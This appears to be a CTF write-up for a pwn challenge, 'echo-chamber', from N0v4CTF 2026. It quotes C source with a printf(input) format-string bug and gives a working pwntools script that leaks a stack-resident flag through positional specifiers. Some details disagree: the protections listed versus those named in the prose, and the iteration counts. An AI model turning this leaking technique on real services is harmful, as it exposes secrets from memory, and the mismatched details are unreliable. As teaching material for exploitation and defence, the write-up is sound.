---
title: echo-chamber
date: 2026-11-30
category: pwn
event: N0v4CTF 2026
standfirst: >-
  Format-string bug in printf(input). The flag is read into a stack buffer before the vulnerable call, so it appears verbatim in the printf varargs and can be dumped with positional specifiers.
summary: N0v4CTF 2026 · format string leaks the flag straight off the stack
solver: w6rst
points: 500
files:
  - echo-chamber
  - chall.c
checksec:
  relro: Partial
  canary: false
  nx: true
  pie: false
  rpath: none
  runpath: none
  fortify: false
---

## Challenge Analysis

The handout includes the source (`chall.c`), which is short enough to quote:

<div class="code">
<pre><code><span class="k">int</span> main(<span class="k">void</span>) {
    <span class="k">char</span> flag[<span class="n">128</span>], input[<span class="n">128</span>];
    setbuf(stdout, <span class="k">NULL</span>);
    fgets(flag, <span class="k">sizeof</span>(flag), fopen(<span class="s">"/flag.txt"</span>, <span class="s">"r"</span>));
<!-- -->
    <span class="k">for</span> (<span class="k">int</span> i = <span class="n">0</span>; i &lt; <span class="n">16</span>; i++) {
        printf(<span class="s">"&gt; "</span>);
        <span class="k">if</span> (!fgets(input, <span class="k">sizeof</span>(input), stdin)) break;
        printf(input);
    }
}</code></pre>
</div>

Two things matter:

1. `printf(input)` passes attacker data as the **format string**, with no variadic arguments.
2. `flag` is on the stack, already filled, for the whole lifetime of the process.

The loop gives 16 attempts on a single connection, and `fgets(input, 128, ...)` limits each line to 127 bytes (127 usable characters plus the newline).

Binary protections (`PIE`, `NX`, `Full RELRO`, canary) are irrelevant here: the flag is simply readable through the format string.

## Vulnerability

`printf(input)` with no arguments makes every `%p` read from the register-save area and then from the caller's stack. Since `flag[128]` lives in that same frame, its bytes are consumed as if they were integer arguments.

Measured layout with a local marker:

<div class="code">
<pre><code>arg 22 -&gt; "NVR{LOCA"     (bytes 0..7)
arg 23 -&gt; "L_MARKER"
arg 24 -&gt; "..."          (8 bytes at a time)
...</code></pre>
</div>

The interesting subtlety is that args 1-3 sometimes contain the *tail* of the string (leftovers from the `fgets`/`strcspn` internals), so a naive `%p` scan can suggest the flag starts at arg 1. Checking the byte content is what shows the real start is arg 22.

Because the line cap is 127 bytes, a single format string can hold roughly 15 `%N$lx` specifiers.

## Exploitation

Batch the dump over the 16 loop iterations: eight lines of 15 specifiers already covers args 22..141, far more than the 128-byte buffer.

For each line, parse the hex values, pack each as 8 little-endian bytes, append, and stop at the first `}`. Printing the reconstructed bytes yields the flag directly; no libc or PIE knowledge is needed.

Run `python3 exploit.py <host> <port> REMOTE` (add `GDB` for a debugger session):

<div class="code">
  <div class="code-cap">exploit.py</div>
<pre><code><span class="k">import</span> sys
<span class="k">from</span> pwn <span class="k">import</span> *
<!-- -->
<span class="k">def</span> start(argv=[], *a, **kw):
    <span class="k">if</span> args.GDB:
        <span class="k">return</span> gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    <span class="k">elif</span> args.REMOTE:
        <span class="k">return</span> remote(sys.argv[<span class="n">1</span>], int(sys.argv[<span class="n">2</span>]), *a, **kw)
    <span class="k">else</span>:
        <span class="k">return</span> process([exe] + argv, *a, **kw)
<!-- -->
gdbscript = <span class="s">'''
init-pwndbg
set follow-fork-mode parent
set follow-exec-mode same
continue
'''</span>.format(**locals())
<!-- -->
exe = <span class="s">'./x/echo-chamber/echo-chamber'</span>
elf = context.binary = ELF(exe, checksec=<span class="k">False</span>)
context.terminal = [<span class="s">'tmux'</span>, <span class="s">'splitw'</span>, <span class="s">'-h'</span>]
context.log_level = <span class="s">'info'</span>   <span class="c"># 'debug' for packet tracing</span>
<!-- -->
<span class="k">def</span> logleak(name, val):  log.success(name+<span class="s">' = %#x'</span> % val)
<span class="k">def</span> loglibc(): log.success(<span class="s">'libc addr = %#x'</span> % libc.address)
<span class="k">def</span> logpie(): log.success(<span class="s">'pie addr = %#x'</span> % elf.address)
<span class="k">def</span> sa(delim,data): <span class="k">return</span> io.sendafter(delim,data)
<span class="k">def</span> sla(delim,line): <span class="k">return</span> io.sendlineafter(delim,line)
<span class="k">def</span> sl(line): <span class="k">return</span> io.sendline(line)
<!-- -->
<!-- -->
<span class="c"># ===========================================================</span>
<span class="c">#                    EXPLOIT GOES HERE</span>
<span class="c"># ===========================================================</span>
<!-- -->
<!-- -->
flag = b<span class="s">""</span>
io = start()
io.recvuntil(b<span class="s">'&gt; '</span>)
<!-- -->
<span class="k">for</span> lo <span class="k">in</span> range(<span class="n">22</span>, <span class="n">82</span>, <span class="n">15</span>):
    sl(b<span class="s">","</span>.join((<span class="s">"%%%d$lx"</span> % i).encode() <span class="k">for</span> i <span class="k">in</span> range(lo, lo + <span class="n">15</span>)))
    line = io.recvuntil(b<span class="s">'&gt; '</span>, timeout=<span class="n">3</span>).rsplit(b<span class="s">'&gt; '</span>, <span class="n">1</span>)[<span class="n">0</span>]
    <span class="k">for</span> chunk <span class="k">in</span> line.split(b<span class="s">","</span>):
        <span class="k">try</span>:
            flag += int(chunk.strip(), <span class="n">16</span>).to_bytes(<span class="n">8</span>, <span class="s">"little"</span>)
        <span class="k">except</span> ValueError:
            pass
    <span class="k">if</span> b<span class="s">"}"</span> <span class="k">in</span> flag:
        break
<!-- -->
log.success(<span class="s">"flag = "</span> + flag[: flag.index(b<span class="s">"}"</span>) + <span class="n">1</span>].decode(errors=<span class="s">"replace"</span>))
<!-- -->
io.interactive()</code></pre>
</div>
